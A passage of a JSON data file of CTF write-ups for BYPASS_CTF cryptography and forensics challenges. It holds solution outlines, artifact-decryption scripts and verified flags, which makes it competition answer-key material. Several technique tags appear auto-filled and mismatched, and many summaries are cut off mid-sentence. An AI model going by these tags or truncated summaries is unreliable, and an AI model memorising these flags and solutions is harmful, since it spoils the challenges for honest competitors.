VAC4 Container Triage, 5 ECC Solvers & 22-Page Notebook Chain.\n4. Lessons Learned & Hardening: Container Integrity Checks: Always validate container magic bytes, explicit length prefixes (uint32le), and SHA-256 digests in read-only mode before parsing embedded...\n\n## Verified Flag\n```text\nBYPASS_CTF{50m3wh3r3_83y0nd_7h3_w4ll}\n```\n\n## Takeaway\nContainer Integrity Checks: Always validate container magic bytes, explicit length prefixes (uint32le), and SHA-256 digests in read-only mode before parsing embedded JSON or binary payloads.\n"
  },
  {
    "id": "cryptography-vantage",
    "slug": "vantage",
    "title": "VANTAGE",
    "category": "Cryptography",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{4ff1n3_c1ph3r_f4k3_sb0x_l1n34r_br34k_129_qu3r13s}",
    "techniques": [
      "AES-GCM",
      "GF(2) / Linear Algebra",
      "ELF / Binary RE"
    ],
    "summary": "Approach-First Algebraic Cryptanalysis: GF(2)-Linear S-Box Reduction, Known-Plaintext CTR Key Cancellation & Full 128-Bit Key Recovery via Gauss-Jordan Elimination",
    "objective": "VANTAGE implements a custom 128-bit, 10-round SPN block cipher in CTR mode (cipher.py) and provides a captured nonce plus a 76-byte (4.75-block) ciphertext in output.txt. Although the cipher mimics AES-style architecture—with an 8-bit S-box, GF(2^8) MDS/MixColumns diffusion, round-constant XORs, and a 10-round key schedule—an algebraic audit reveals a fatal flaw: the S-box is defined as _rotl8(gmul(x, 0x03), 1),...",
    "triage": "Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): GF(2) Linearity Breakdown, KPA Key Cancellation & Gauss-Jordan Key Recovery. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "approach": "Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): GF(2) Linearity Breakdown, KPA Key Cancellation & Gauss-Jordan Key Recovery. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "keySteps": [
      "Executive Summary: VANTAGE implements a custom 128-bit, 10-round SPN block cipher in CTR mode (cipher.py) and provides a captured nonce plus a 76-byte (4.75-block) ciphertext in output.txt. Although",
      "Known-Plaintext Keystream & Key Recovery Workflow: 4.1 Step 1 — Keystream Recovery via Known Header (0 Key Queries)",
      "Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): GF(2) Linearity Breakdown, KPA Key Cancellation & Gauss-Jordan Key Recovery.",
      "Remediation Notes: Enforce Nonlinear Confusion: Replace GF(2)-linear byte transforms (_rotl8(gmul(x, c), k)) with a genuinely nonlinear S-box (such as finite-field inversion x^(-1) in GF(2^8) followe"
    ],
    "codeSnippet": "",
    "takeaway": "Enforce Nonlinear Confusion: Replace GF(2)-linear byte transforms (_rotl8(gmul(x, c), k)) with a genuinely nonlinear S-box (such as finite-field inversion x^(-1) in GF(2^8) followed by an affine transform, as in AES) so rounds cannot collapse into A*X ^ B*K...",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "AES-GCM",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "GF(2) / Linear Algebra",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify VANTAGE"
      }
    ],
    "markdown": "# VANTAGE\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** AES-GCM, GF(2) / Linear Algebra, ELF / Binary RE\n\n## Challenge Description\n> Approach-First Algebraic Cryptanalysis: GF(2)-Linear S-Box Reduction, Known-Plaintext CTR Key Cancellation & Full 128-Bit Key Recovery via Gauss-Jordan Elimination\n\n## Artifact / Resource Link\n- **Status:** `Remote / Reference Only (No local binary)`\n\n## Challenge Overview & Key Insight\nVANTAGE implements a custom 128-bit, 10-round SPN block cipher in CTR mode (cipher.py) and provides a captured nonce plus a 76-byte (4.75-block) ciphertext in output.txt. Although the cipher mimics AES-style architecture—with an 8-bit S-box, GF(2^8) MDS/MixColumns diffusion, round-constant XORs, and a 10-round key schedule—an algebraic audit reveals a fatal flaw: the S-box is defined as _rotl8(gmul(x, 0x03), 1),...\n\n**Recon & Observations:** Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): GF(2) Linearity Breakdown, KPA Key Cancellation & Gauss-Jordan Key Recovery. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.\n\n## Step-by-Step Approach / Exploit / Math\nFigure 6.1 — Reconstructed Pipeline (Not a Live Capture): GF(2) Linearity Breakdown, KPA Key Cancellation & Gauss-Jordan Key Recovery. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.\n\n1. Executive Summary: VANTAGE implements a custom 128-bit, 10-round SPN block cipher in CTR mode (cipher.py) and provides a captured nonce plus a 76-byte (4.75-block) ciphertext in output.txt. Although\n2. Known-Plaintext Keystream & Key Recovery Workflow: 4.1 Step 1 — Keystream Recovery via Known Header (0 Key Queries)\n3. Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): GF(2) Linearity Breakdown, KPA Key Cancellation & Gauss-Jordan Key Recovery.\n4. Remediation Notes: Enforce Nonlinear Confusion: Replace GF(2)-linear byte transforms (_rotl8(gmul(x, c), k)) with a genuinely nonlinear S-box (such as finite-field inversion x^(-1) in GF(2^8) followe\n\n## Verified Flag\n```text\nBYPASS_CTF{4ff1n3_c1ph3r_f4k3_sb0x_l1n34r_br34k_129_qu3r13s}\n```\n\n## Takeaway\nEnforce Nonlinear Confusion: Replace GF(2)-linear byte transforms (_rotl8(gmul(x, c), k)) with a genuinely nonlinear S-box (such as finite-field inversion x^(-1) in GF(2^8) followed by an affine transform, as in AES) so rounds cannot collapse into A*X ^ B*K...\n"
  },
  {
    "id": "cryptography-when-the-network-went-dark",
    "slug": "when-the-network-went-dark",
    "title": "When the Network Went Dark",
    "category": "Cryptography",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS{the_infection_outlived_the_network_bb44fd920c4bb893a5893dbd70065310}",
    "techniques": [
      "Lattice / LLL"
    ],
    "summary": "Decades after the outbreak, an abandoned FEDRA relay network continues to transmit fragmented recordings. The operators are long gone, but something within the corrupted signals",
    "objective": "Decades after the outbreak, an abandoned FEDRA relay network continues to transmit fragmented recordings. The operators are long gone, but something within the corrupted signals has survived. Flag format: `BYPASS{...}` Provided Resources: - `cordyceps.py` - `recovered_signal.json` The files were supplied in `when_the_network_went_dark.zip`.",
    "triage": "Inspection of `cordyceps.py` establishes the challenge parameters: The generator creates twelve captures, one for each modulus in `Q`. Each capture contains rows of the form: where `t` is a profile index, `g` is a multiplier, `a` is a 38-element vector, and `b` is a six-element modular observation.",
    "approach": "1. Inspect the generator and capture structure. The supplied files were `cordyceps.py` and `recovered_signal.json`. The generator established the dimensions, modulus list, profile construction, modular observation equation and transmission format. 2. Combine the twelve modular captures. Observations from all twelve moduli were combined into a common lattice. This exploited the shared hidden profile structure across captures rather than treating each modular system independently.",
    "keySteps": [
      "When the Network Went Dark: Points: 200 Author: `jasuskixd` Category: Cryptography — Lattice Reduction",
      "Challenge Description: > Decades after the outbreak, an abandoned FEDRA relay network continues to transmit fragmented recordings. The operators are long gone, but something within the corrupte",
      "Challenge Overview: The challenge generated twelve modular captures containing noisy linear observations of hidden structured profiles. The objective was to recover the shared hidden profile",
      "Tools Used: - Python 3 - Lattice reduction using LLL - SHA-256 - SHAKE-256 - HMAC-SHA256 - JSON serialization Unavailable: The exact LLL implementation/library, version, solver scrip",
      "Initial Observations: Inspection of `cordyceps.py` establishes the challenge parameters: The generator creates twelve captures, one for each modulus in `Q`. Each capture contains rows of the f"
    ],
    "codeSnippet": "stream = hashlib.shake_256(\n    b\"radio\\x00\" + key + nonce\n).digest(len(flag))\n\nciphertext = bytes(a ^ b for a, b in zip(flag, stream))\n\ntag = hmac.digest(\n    key,\n    b\"verify\\x00\" + nonce + ciphertext,\n    \"sha256\"\n)",
    "takeaway": "The recovered flag is: Verification: The computed HMAC-SHA256 exactly matches the authentication tag contained in the transmission. The flag is reported as cryptographically verified, not guessed.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Analysis",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify When the Network Went Dark"
      }
    ],
    "markdown": "# When the Network Went Dark\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL\n\n## Challenge Description\n> Decades after the outbreak, an abandoned FEDRA relay network continues to transmit fragmented recordings. The operators are long gone, but something within the corrupted signals\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Cryptography/when the network went dark/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/when%20the%20network%20went%20dark)\n- **Key Artifacts:** `when_the_network_went_dark.zip`\n\n## Challenge Overview & Key Insight\nDecades after the outbreak, an abandoned FEDRA relay network continues to transmit fragmented recordings. The operators are long gone, but something within the corrupted signals has survived. Flag format: `BYPASS{...}` Provided Resources: - `cordyceps.py` - `recovered_signal.json` The files were supplied in `when_the_network_went_dark.zip`.\n\n**Recon & Observations:** Inspection of `cordyceps.py` establishes the challenge parameters: The generator creates twelve captures, one for each modulus in `Q`. Each capture contains rows of the form: where `t` is a profile index, `g` is a multiplier, `a` is a 38-element vector, and `b` is a six-element modular observation.\n\n## Step-by-Step Approach / Exploit / Math\n1. Inspect the generator and capture structure. The supplied files were `cordyceps.py` and `recovered_signal.json`. The generator established the dimensions, modulus list, profile construction, modular observation equation and transmission format. 2. Combine the twelve modular captures. Observations from all twelve moduli were combined into a common lattice. This exploited the shared hidden profile structure across captures rather than treating each modular system independently.\n\n1. When the Network Went Dark: Points: 200 Author: `jasuskixd` Category: Cryptography — Lattice Reduction\n2. Challenge Description: > Decades after the outbreak, an abandoned FEDRA relay network continues to transmit fragmented recordings. The operators are long gone, but something within the corrupte\n3. Challenge Overview: The challenge generated twelve modular captures containing noisy linear observations of hidden structured profiles. The objective was to recover the shared hidden profile\n4. Tools Used: - Python 3 - Lattice reduction using LLL - SHA-256 - SHAKE-256 - HMAC-SHA256 - JSON serialization Unavailable: The exact LLL implementation/library, version, solver scrip\n5. Initial Observations: Inspection of `cordyceps.py` establishes the challenge parameters: The generator creates twelve captures, one for each modulus in `Q`. Each capture contains rows of the f\n\n## Key Commands / Script\n```python\nstream = hashlib.shake_256(\n    b\"radio\\x00\" + key + nonce\n).digest(len(flag))\n\nciphertext = bytes(a ^ b for a, b in zip(flag, stream))\n\ntag = hmac.digest(\n    key,\n    b\"verify\\x00\" + nonce + ciphertext,\n    \"sha256\"\n)\n```\n\n## Verified Flag\n```text\nBYPASS{the_infection_outlived_the_network_bb44fd920c4bb893a5893dbd70065310}\n```\n\n## Takeaway\nThe recovered flag is: Verification: The computed HMAC-SHA256 exactly matches the authentication tag contained in the transmission. The flag is reported as cryptographically verified, not guessed.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/when%20the%20network%20went%20dark",
    "artifactLabel": "artifacts/Cryptography/when the network went dark/",
    "artifactFiles": [
      "when_the_network_went_dark.zip"
    ]
  },
  {
    "id": "forensics-a-photograph-of-sarah",
    "slug": "a-photograph-of-sarah",
    "title": "A Photograph of Sarah",
    "category": "Forensics",
    "points": 100,
    "difficulty": "easy",
    "flag": "BYPASS_CTF{4_m3m0ry_7h3_w0rld_c4nn07_3r453}",
    "techniques": [
      "AES-GCM",
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra"
    ],
    "summary": "A Photograph for Sarah > Points: 100 > Author: `jasuskixd` > > Among the belongings left behind in an abandoned house, Joel finds a contact sheet with paired photographs. Several",
    "objective": "A Photograph for Sarah > Points: 100 > Author: `jasuskixd` > > Among the belongings left behind in an abandoned house, Joel finds a contact sheet with paired photographs. Several of the exposures look distorted, while others have tiny differences that seem deliberate. Someone used the surviving image record to preserve a message that could not safely be written on paper.",
    "triage": "Analyzed provided Forensics artifacts.",
    "approach": "#### Challenge Overview The objective is to recover a hidden flag from a multi-stage forensic/steganographic BMP file. The image contains an embedded trailing payload (`PHOT4`) holding calibration metadata for 8 paired `19×19` grayscale image panels and a 21-page encrypted notebook (`sealed field notes`). Solving the BMP panels produces the initial 40-byte hex token, which decrypts page 1.",
    "keySteps": [
      "Challenge Description: > A Photograph for Sarah > Points: 100 > Author: `jasuskixd` > > Among the belongings left behind in an abandoned house, Joel finds a contact sheet with paired photograph",
      "Solution: #### Challenge Overview The objective is to recover a hidden flag from a multi-stage forensic/steganographic BMP file. The image contains an embedded trailing payload (`P",
      "C. Missing Information: 1. Official Challenge Category: The original challenge prompt did not specify a category label (e.g., Forensics, Steganography, Misc, or Crypto). Confirm the official cat"
    ],
    "codeSnippet": "import json, hashlib, hmac, base64, struct, zlib\n\nwith open(\"phot4.json\") as f:\n    NB = json.load(f)[\"notebook\"]\nSALT = bytes.fromhex(NB[\"salt\"])\n\ndef decrypt_and_save(n, prev_answer):\n    page = NB[\"pages\"][n-1]\n    assert page[\"number\"] == n\n    key = hashlib.sha256(prev_answer.encode(\"utf-8\") + SALT).digest()\n    ct = base64.b64decode(page[\"body\"])\n    ks = bytearray()\n    counter = 0\n    while len(ks) < len(ct):\n        ks.extend(hmac.new(key, struct.pack(\">HI\", n, counter), hashlib.sha256).digest())\n        counter += 1\n    pt = zlib.decompress(bytes(a ^ b for a, b in zip(ct, ks)))\n    assert hashlib.sha256(pt).hexdigest() == page[\"sha256\"], f\"SHA mismatch on page {n}\"\n    text = pt.decode(\"utf-8\")\n    with open(f\"page_{n:02d}.txt\", \"w\") as f:\n        f.write(text)\n    print(f\"=== PAGE {n} (len={len(text)}) ===\")\n    try:\n        obj = json.loads(text)\n        print(\"Description:\\n\", obj.get(\"description\", \"\"))\n        for k, v in obj.items():\n            if k in (\"description\", \"evidence\"):\n                continue\n            print(f\"  {k}: {v}\")\n        if \"evidence\" in obj:\n            print(\"Evidence:\")\n            for e in obj[\"evidence\"]:\n                extra = \"\"\n                if \"base64\" in e: extra += f\" b64={len(e['base64'])}\"\n                if \"json\" in e: extra += f\" json_keys={list(e['json'].keys()) if isinstance(e['json'], dict) else type(e['json']).__name__}\"\n                if \"text\" in e: extra += f\" text_len={len(e['text'])}\"\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "1. Official Challenge Category: The original challenge prompt did not specify a category label (e.g., Forensics, Steganography, Misc, or Crypto). Confirm the official category from the competition scoreboard. 2.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "AES-GCM",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify A Photograph of Sarah"
      }
    ],
    "markdown": "# A Photograph of Sarah\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 100\n- **Difficulty:** Easy\n- **Techniques:** AES-GCM, Lattice / LLL, RSA, GF(2) / Linear Algebra\n\n## Challenge Description\n> A Photograph for Sarah > Points: 100 > Author: `jasuskixd` > > Among the belongings left behind in an abandoned house, Joel finds a contact sheet with paired photographs. Several\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Forensics/A Photograph of Sarah/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/A%20Photograph%20of%20Sarah)\n- **Key Artifacts:** `A_Photograph_for_Sarah.bmp`, `notebook-output.txt`, `token-recovery.txt`\n\n## Challenge Overview & Key Insight\nA Photograph for Sarah > Points: 100 > Author: `jasuskixd` > > Among the belongings left behind in an abandoned house, Joel finds a contact sheet with paired photographs. Several of the exposures look distorted, while others have tiny differences that seem deliberate. Someone used the surviving image record to preserve a message that could not safely be written on paper.\n\n**Recon & Observations:** Analyzed provided Forensics artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview The objective is to recover a hidden flag from a multi-stage forensic/steganographic BMP file. The image contains an embedded trailing payload (`PHOT4`) holding calibration metadata for 8 paired `19×19` grayscale image panels and a 21-page encrypted notebook (`sealed field notes`). Solving the BMP panels produces the initial 40-byte hex token, which decrypts page 1.\n\n1. Challenge Description: > A Photograph for Sarah > Points: 100 > Author: `jasuskixd` > > Among the belongings left behind in an abandoned house, Joel finds a contact sheet with paired photograph\n2. Solution: #### Challenge Overview The objective is to recover a hidden flag from a multi-stage forensic/steganographic BMP file. The image contains an embedded trailing payload (`P\n3. C. Missing Information: 1. Official Challenge Category: The original challenge prompt did not specify a category label (e.g., Forensics, Steganography, Misc, or Crypto). Confirm the official cat\n\n## Key Commands / Script\n```python\nimport json, hashlib, hmac, base64, struct, zlib\n\nwith open(\"phot4.json\") as f:\n    NB = json.load(f)[\"notebook\"]\nSALT = bytes.fromhex(NB[\"salt\"])\n\ndef decrypt_and_save(n, prev_answer):\n    page = NB[\"pages\"][n-1]\n    assert page[\"number\"] == n\n    key = hashlib.sha256(prev_answer.encode(\"utf-8\") + SALT).digest()\n    ct = base64.b64decode(page[\"body\"])\n    ks = bytearray()\n    counter = 0\n    while len(ks) < len(ct):\n        ks.extend(hmac.new(key, struct.pack(\">HI\", n, counter), hashlib.sha256).digest())\n        counter += 1\n    pt = zlib.decompress(bytes(a ^ b for a, b in zip(ct, ks)))\n    assert hashlib.sha256(pt).hexdigest() == page[\"sha256\"], f\"SHA mismatch on page {n}\"\n    text = pt.decode(\"utf-8\")\n    with open(f\"page_{n:02d}.txt\", \"w\") as f:\n        f.write(text)\n    print(f\"=== PAGE {n} (len={len(text)}) ===\")\n    try:\n        obj = json.loads(text)\n        print(\"Description:\\n\", obj.get(\"description\", \"\"))\n        for k, v in obj.items():\n            if k in (\"description\", \"evidence\"):\n                continue\n            print(f\"  {k}: {v}\")\n        if \"evidence\" in obj:\n            print(\"Evidence:\")\n            for e in obj[\"evidence\"]:\n                extra = \"\"\n                if \"base64\" in e: extra += f\" b64={len(e['base64'])}\"\n                if \"json\" in e: extra += f\" json_keys={list(e['json'].keys()) if isinstance(e['json'], dict) else type(e['json']).__name__}\"\n                if \"text\" in e: extra += f\" text_len={len(e['text'])}\"\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{4_m3m0ry_7h3_w0rld_c4nn07_3r453}\n```\n\n## Takeaway\n1. Official Challenge Category: The original challenge prompt did not specify a category label (e.g., Forensics, Steganography, Misc, or Crypto). Confirm the official category from the competition scoreboard. 2.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/A%20Photograph%20of%20Sarah",
    "artifactLabel": "artifacts/Forensics/A Photograph of Sarah/",
    "artifactFiles": [
      "A_Photograph_for_Sarah.bmp",
      "notebook-output.txt",
      "token-recovery.txt"
    ]
  },
  {
    "id": "forensics-ashen-testament",
    "slug": "ashen-testament",
    "title": "Ashen Testament",
    "category": "Forensics",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{ashen_testament_f2bb92ca22d2d6683f745cf3da6b7e86}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC"
    ],
    "summary": "Provided Resources: - Disk image: `Ashen_Testament.img` (stored locally as `media_1798320775348_949af318.img`) - Size: `2,319,360` bytes (`4,530` sectors × `512` bytes, zero remain",
    "objective": "Provided Resources: - Disk image: `Ashen_Testament.img` (stored locally as `media_1798320775348_949af318.img`) - Size: `2,319,360` bytes (`4,530` sectors × `512` bytes, zero remainder) - SHA-256: `230a93418c5a1c12889c1f7135a2688a4831a8ea935a435fc5baded7737be306` - No external URLs were provided.",
    "triage": "Analyzed provided Forensics artifacts.",
    "approach": "#### Challenge Overview `Ashen_Testament.img` is a custom 512-byte-sector forensic disk image containing two sequential layers: 1. Layer 1 (`ASHN2` / `CLK2` / `HIX2` / `PLF2`): A dual-medium, clock-offset, hash-chained record log (with decoy forks and corrupted sectors) that hides a zlib-compressed dispatch token (`DISPATCH-...`). 2. Layer 2 (`PLV4` / `PLX4` / `PLR4`): A 55-stage chained archive where each `PLX4` stream is encrypted by XORing with `SHAKE256(\"AT\" previous)` and zlib-compressed.",
    "keySteps": [
      "Challenge Description: Provided Resources: - Disk image: `Ashen_Testament.img` (stored locally as `media_1798320775348_949af318.img`) - Size: `2,319,360` bytes (`4,530` sectors × `512` bytes, z",
      "Solution: #### Challenge Overview `Ashen_Testament.img` is a custom 512-byte-sector forensic disk image containing two sequential layers: 1. Layer 1 (`ASHN2` / `CLK2` / `HIX2` / `P",
      "C. Missing Information: 3. Standalone Per-Stage Scripts: Stages 1–54 were solved via inline `python3` heredocs rather than saved standalone `.py` files (though `driver.py`, `chain_payload.bin`,"
    ],
    "codeSnippet": "#!/usr/bin/env python3\nimport struct, zlib, hashlib, json, sys, os\nfrom collections import defaultdict\n\nIMG_PATH = '/home/gulshan/.gemini/antigravity/brain/fcedb636-6126-46dd-b9f8-f2ced5506d7d/.user_uploaded/media_1798320775348_949af318.img'\nSTATE_PATH = '/home/gulshan/.gemini/antigravity/brain/fcedb636-6126-46dd-b9f8-f2ced5506d7d/scratch/state.json'\n\n_PLX_CACHE = None\n\ndef load_plx():\n    global _PLX_CACHE\n    if _PLX_CACHE is not None:\n        return _PLX_CACHE\n    data = open(IMG_PATH, 'rb').read()\n    n_sec = len(data) // 512\n    plx_by_a = defaultdict(dict)\n    plx_total_c = {}\n    for i in range(n_sec):\n        sec = data[i*512:(i+1)*512]\n        if sec[:4] != b'PLX4':\n            continue\n        a, b, c, length = struct.unpack('>HHHH', sec[4:12])\n        if 12 + length + 4 > 512:\n            continue\n        crc = struct.unpack('>I', sec[12+length:12+length+4])[0]\n        if crc != (zlib.crc32(sec[:12+length]) & 0xffffffff):\n            continue\n        plx_by_a[a][b] = sec[12:12+length]\n        plx_total_c[a] = c\n    _PLX_CACHE = {a: b''.join(plx_by_a[a][b] for b in range(plx_total_c[a])) for a in plx_by_a}\n    return _PLX_CACHE\n\ndef unpack_stage(seq, prev_str):\n    plx = load_plx()\n    ct = plx[seq]\n    ks = hashlib.shake_256(b'AT' + struct.pack('>I', seq) + prev_str.encode('utf-8')).digest(len(ct))\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "3. Standalone Per-Stage Scripts: Stages 1–54 were solved via inline `python3` heredocs rather than saved standalone `.py` files (though `driver.py`, `chain_payload.bin`, and `state.json` containing all 55 verified stage inputs are preserved in the scratch...",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Ashen Testament"
      }
    ],
    "markdown": "# Ashen Testament\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC\n\n## Challenge Description\n> Provided Resources: - Disk image: `Ashen_Testament.img` (stored locally as `media_1798320775348_949af318.img`) - Size: `2,319,360` bytes (`4,530` sectors × `512` bytes, zero remain\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Forensics/Ashen Testament/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/Ashen%20Testament)\n- **Key Artifacts:** `Ashen_Testament.img`, `dispatch-output.txt`, `solver-output.txt`\n\n## Challenge Overview & Key Insight\nProvided Resources: - Disk image: `Ashen_Testament.img` (stored locally as `media_1798320775348_949af318.img`) - Size: `2,319,360` bytes (`4,530` sectors × `512` bytes, zero remainder) - SHA-256: `230a93418c5a1c12889c1f7135a2688a4831a8ea935a435fc5baded7737be306` - No external URLs were provided.\n\n**Recon & Observations:** Analyzed provided Forensics artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview `Ashen_Testament.img` is a custom 512-byte-sector forensic disk image containing two sequential layers: 1. Layer 1 (`ASHN2` / `CLK2` / `HIX2` / `PLF2`): A dual-medium, clock-offset, hash-chained record log (with decoy forks and corrupted sectors) that hides a zlib-compressed dispatch token (`DISPATCH-...`). 2. Layer 2 (`PLV4` / `PLX4` / `PLR4`): A 55-stage chained archive where each `PLX4` stream is encrypted by XORing with `SHAKE256(\"AT\" previous)` and zlib-compressed.\n\n1. Challenge Description: Provided Resources: - Disk image: `Ashen_Testament.img` (stored locally as `media_1798320775348_949af318.img`) - Size: `2,319,360` bytes (`4,530` sectors × `512` bytes, z\n2. Solution: #### Challenge Overview `Ashen_Testament.img` is a custom 512-byte-sector forensic disk image containing two sequential layers: 1. Layer 1 (`ASHN2` / `CLK2` / `HIX2` / `P\n3. C. Missing Information: 3. Standalone Per-Stage Scripts: Stages 1–54 were solved via inline `python3` heredocs rather than saved standalone `.py` files (though `driver.py`, `chain_payload.bin`,\n\n## Key Commands / Script\n```python\n#!/usr/bin/env python3\nimport struct, zlib, hashlib, json, sys, os\nfrom collections import defaultdict\n\nIMG_PATH = '/home/gulshan/.gemini/antigravity/brain/fcedb636-6126-46dd-b9f8-f2ced5506d7d/.user_uploaded/media_1798320775348_949af318.img'\nSTATE_PATH = '/home/gulshan/.gemini/antigravity/brain/fcedb636-6126-46dd-b9f8-f2ced5506d7d/scratch/state.json'\n\n_PLX_CACHE = None\n\ndef load_plx():\n    global _PLX_CACHE\n    if _PLX_CACHE is not None:\n        return _PLX_CACHE\n    data = open(IMG_PATH, 'rb').read()\n    n_sec = len(data) // 512\n    plx_by_a = defaultdict(dict)\n    plx_total_c = {}\n    for i in range(n_sec):\n        sec = data[i*512:(i+1)*512]\n        if sec[:4] != b'PLX4':\n            continue\n        a, b, c, length = struct.unpack('>HHHH', sec[4:12])\n        if 12 + length + 4 > 512:\n            continue\n        crc = struct.unpack('>I', sec[12+length:12+length+4])[0]\n        if crc != (zlib.crc32(sec[:12+length]) & 0xffffffff):\n            continue\n        plx_by_a[a][b] = sec[12:12+length]\n        plx_total_c[a] = c\n    _PLX_CACHE = {a: b''.join(plx_by_a[a][b] for b in range(plx_total_c[a])) for a in plx_by_a}\n    return _PLX_CACHE\n\ndef unpack_stage(seq, prev_str):\n    plx = load_plx()\n    ct = plx[seq]\n    ks = hashlib.shake_256(b'AT' + struct.pack('>I', seq) + prev_str.encode('utf-8')).digest(len(ct))\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{ashen_testament_f2bb92ca22d2d6683f745cf3da6b7e86}\n```\n\n## Takeaway\n3. Standalone Per-Stage Scripts: Stages 1–54 were solved via inline `python3` heredocs rather than saved standalone `.py` files (though `driver.py`, `chain_payload.bin`, and `state.json` containing all 55 verified stage inputs are preserved in the scratch...\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/Ashen%20Testament",
    "artifactLabel": "artifacts/Forensics/Ashen Testament/",
    "artifactFiles": [
      "Ashen_Testament.img",
      "dispatch-output.txt",
      "solver-output.txt"
    ]
  },
  {
    "id": "forensics-boston-ash-archive",
    "slug": "boston-ash-archive",
    "title": "Boston Ash Archive",
    "category": "Forensics",
    "points": 150,
    "difficulty": "medium",
    "flag": "BYPASS_CTF{c1nd3r5_c4nn07_8ury_7ru7h}",
    "techniques": [
      "RSA",
      "Reed-Solomon / ECC",
      "SQLite Forensics",
      "SQLi / Web"
    ],
    "summary": "Approach-First Nested SQLite & Cryptographic Forensics: GF(256) Reed-Solomon Recovery, XOR-Delta Journal Reconstruction, RBL7 Linking & 20-Stage Chained PLR4 Solving",
    "objective": "Boston Ash Archive models a burned FEDRA administrative wing archive containing damaged sector fragments, competing revisions, and references to missing records inside Boston_Ash_Archive.sqlite (675,840 bytes). An approach-first forensic workflow preserves the original SQLite artifact in read-only mode while peeling back four encapsulation layers: (1) three nested SQLite volumes recovered sequentially via GF(256)...",
    "triage": "3.1 Read-Only Triage & Three Nested SQLite Volumes Forensic hygiene begins by opening Boston_Ash_Archive.sqlite strictly in read-only mode (or working on verified copies) so original timestamps, WAL/journal artifacts, and carved fragments remain untouched.",
    "approach": "Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Nested SQLite Volumes, sealed_evidence & 20-Stage PLR4 Chain. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "keySteps": [
      "Executive Summary: Boston Ash Archive models a burned FEDRA administrative wing archive containing damaged sector fragments, competing revisions, and references to missing records inside Boston_Ash_A",
      "Step-by-Step Reconstruction Workflow: 3.1 Read-Only Triage & Three Nested SQLite Volumes",
      "Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Nested SQLite Volumes, sealed_evidence & 20-Stage PLR4 Chain.",
      "Remediation & Lessons Learned: Read-Only Evidence Handling: Always inspect archives and SQLite databases in read-only mode (or hash-verified working copies) so carved fragments, unallocated pages,..."
    ],
    "codeSnippet": "",
    "takeaway": "Read-Only Evidence Handling: Always inspect archives and SQLite databases in read-only mode (or hash-verified working copies) so carved fragments, unallocated pages, and journal deltas are never overwritten.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Reed-Solomon / ECC",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Boston Ash Archive"
      }
    ],
